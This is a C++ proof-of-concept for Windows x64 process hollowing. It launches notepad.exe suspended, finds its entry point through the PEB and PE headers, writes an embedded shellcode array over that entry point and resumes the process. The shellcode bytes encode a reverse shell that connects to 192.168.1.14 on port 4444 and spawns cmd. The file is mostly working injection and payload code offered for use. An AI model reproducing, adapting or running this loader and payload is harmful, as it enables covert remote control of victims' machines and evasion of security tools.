/*
    Process Hollowing / Entry Point Patching POC (x64)
    Translates original C# logic to C++
    Target: Windows x64
*/

#include <iostream>
#include <windows.h>
#include <winternl.h> // Includes definitions for PEB and PROCESS_BASIC_INFORMATION

using namespace std;

// Define function pointer for ZwQueryInformationProcess since we load it dynamically
typedef NTSTATUS(NTAPI* pZwQueryInformationProcess)(
    HANDLE ProcessHandle,
    PROCESSINFOCLASS ProcessInformationClass,
    PVOID ProcessInformation,
    ULONG ProcessInformationLength,
    PULONG ReturnLength
);

int main()
{
    // ---------------------------------------------------------
    // STEP 0: Payload Preparation
    // ---------------------------------------------------------

    // NOTE: Updated with user-provided shellcode (String Literal Format)
    // This looks like raw shellcode (starts with 0xFC - cld), so no decryption is needed.
    unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33"
"\x32\x00\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00"
"\x00\x49\x89\xe5\x49\xbc\x02\x00\x11\x5c\xc0\xa8\x01\x0e"
"\x41\x54\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07"
"\xff\xd5\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29"
"\x80\x6b\x00\xff\xd5\x50\x50\x4d\x31\xc9\x4d\x31\xc0\x48"
"\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41\xba\xea"
"\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58\x4c\x89"
"\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5\x48\x81"
"\xc4\x40\x02\x00\x00\x49\xb8\x63\x6d\x64\x00\x00\x00\x00"
"\x00\x41\x50\x41\x50\x48\x89\xe2\x57\x57\x57\x4d\x31\xc0"
"\x6a\x0d\x59\x41\x50\xe2\xfc\x66\xc7\x44\x24\x54\x01\x01"
"\x48\x8d\x44\x24\x18\xc6\x00\x68\x48\x89\xe6\x56\x50\x41"
"\x50\x41\x50\x41\x50\x49\xff\xc0\x41\x50\x49\xff\xc8\x4d"
"\x89\xc1\x4c\x89\xc1\x41\xba\x79\xcc\x3f\x86\xff\xd5\x48"
"\x31\xd2\x48\xff\xca\x8b\x0e\x41\xba\x08\x87\x1d\x60\xff"
"\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd\x9d\xff\xd5"
"\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
"\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5";

    // ---------------------------------------------------------
    // STEP 1: Create the target process in a suspended state
    // ---------------------------------------------------------

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi = { 0 };

    // CreateProcessA for ANSI strings
    if (!CreateProcessA(
        "C:\\Windows\\System32\\notepad.exe",
        NULL, NULL, NULL, FALSE,
        CREATE_SUSPENDED,
        NULL, NULL, &si, &pi))
    {
        cout << "[-] Failed to create process. Error: " << GetLastError() << endl;
        return 1;
    }

    cout << "[1] Created suspended 'notepad.exe' with ProcId " << pi.dwProcessId << endl;

    // ---------------------------------------------------------
    // STEP 2: Get the address of the Process Environment Block (PEB)
    // ---------------------------------------------------------

    // Load ntdll.dll to get ZwQueryInformationProcess
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    pZwQueryInformationProcess ZwQueryInfoProcess =
        (pZwQueryInformationProcess)GetProcAddress(hNtdll, "ZwQueryInformationProcess");

    if (!ZwQueryInfoProcess) {
        cout << "[-] Could not resolve ZwQueryInformationProcess." << endl;
        TerminateProcess(pi.hProcess, 1);
        return 1;
    }

    PROCESS_BASIC_INFORMATION pbi;
    ULONG returnLength = 0;

    // 0 = ProcessBasicInformation
    // We must cast 0 to PROCESSINFOCLASS because GCC is strict about enum conversions
    ZwQueryInfoProcess(
        pi.hProcess,
        (PROCESSINFOCLASS)0,
        &pbi,
        sizeof(pbi),
        &returnLength
    );

    cout << "[2] PEB is at 0x" << hex << pbi.PebBaseAddress << endl;

    // ---------------------------------------------------------
    // STEP 3: Extract the Image Base Address from the PEB
    // ---------------------------------------------------------

    // In x64, the ImageBaseAddress is at PEB + 0x10.
    PVOID imageBaseAddress = 0;
    PVOID pebAddress = pbi.PebBaseAddress;
    PVOID ptrToImageBase = (PSTR)pebAddress + 0x10; // Pointer arithmetic
    SIZE_T bytesRead = 0;

    ReadProcessMemory(
        pi.hProcess,
        ptrToImageBase,
        &imageBaseAddress,
        sizeof(PVOID), // Reading a pointer (8 bytes on x64)
        &bytesRead
    );

    cout << "[3] Image Base Address is 0x" << hex << imageBaseAddress << endl;

    // ---------------------------------------------------------
    // STEP 4: Read the PE structure to find the EntryPoint address
    // ---------------------------------------------------------

    char buffer[0x200]; // Read first 512 bytes
    ReadProcessMemory(
        pi.hProcess,
        imageBaseAddress,
        buffer,
        0x200,
        &bytesRead
    );

    // Parse PE Headers to find EntryPoint
    PIMAGE_DOS_HEADER dosHeader = (PIMAGE_DOS_HEADER)buffer;
    PIMAGE_NT_HEADERS64 ntHeaders = (PIMAGE_NT_HEADERS64)((DWORD64)buffer + dosHeader->e_lfanew);

    // Calculate absolute entry point address
    DWORD entryPointRVA = ntHeaders->OptionalHeader.AddressOfEntryPoint;
    LPVOID entryPointAddress = (LPVOID)((DWORD64)imageBaseAddress + entryPointRVA);

    cout << "[4] Entry Point is 0x" << hex << entryPointAddress << endl;

    // ---------------------------------------------------------
    // STEP 5: Write shellcode at EntryPoint
    // ---------------------------------------------------------

    SIZE_T bytesWritten = 0;

    // Note: sizeof(shellcode) includes the null terminator when using string literals.
    // However, writing one extra null byte usually doesn't affect shellcode execution.
    // If strictness is required, use sizeof(shellcode) - 1.
    WriteProcessMemory(
        pi.hProcess,
        entryPointAddress,
        shellcode,
        sizeof(shellcode),
        &bytesWritten
    );

    cout << "[5] Wrote shellcode to Entry Point" << endl;

    // ---------------------------------------------------------
    // STEP 6: Resume the target process
    // ---------------------------------------------------------

    ResumeThread(pi.hThread);

    cout << "[6] Resumed process thread" << endl;

    // Cleanup handles
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    return 0;
}
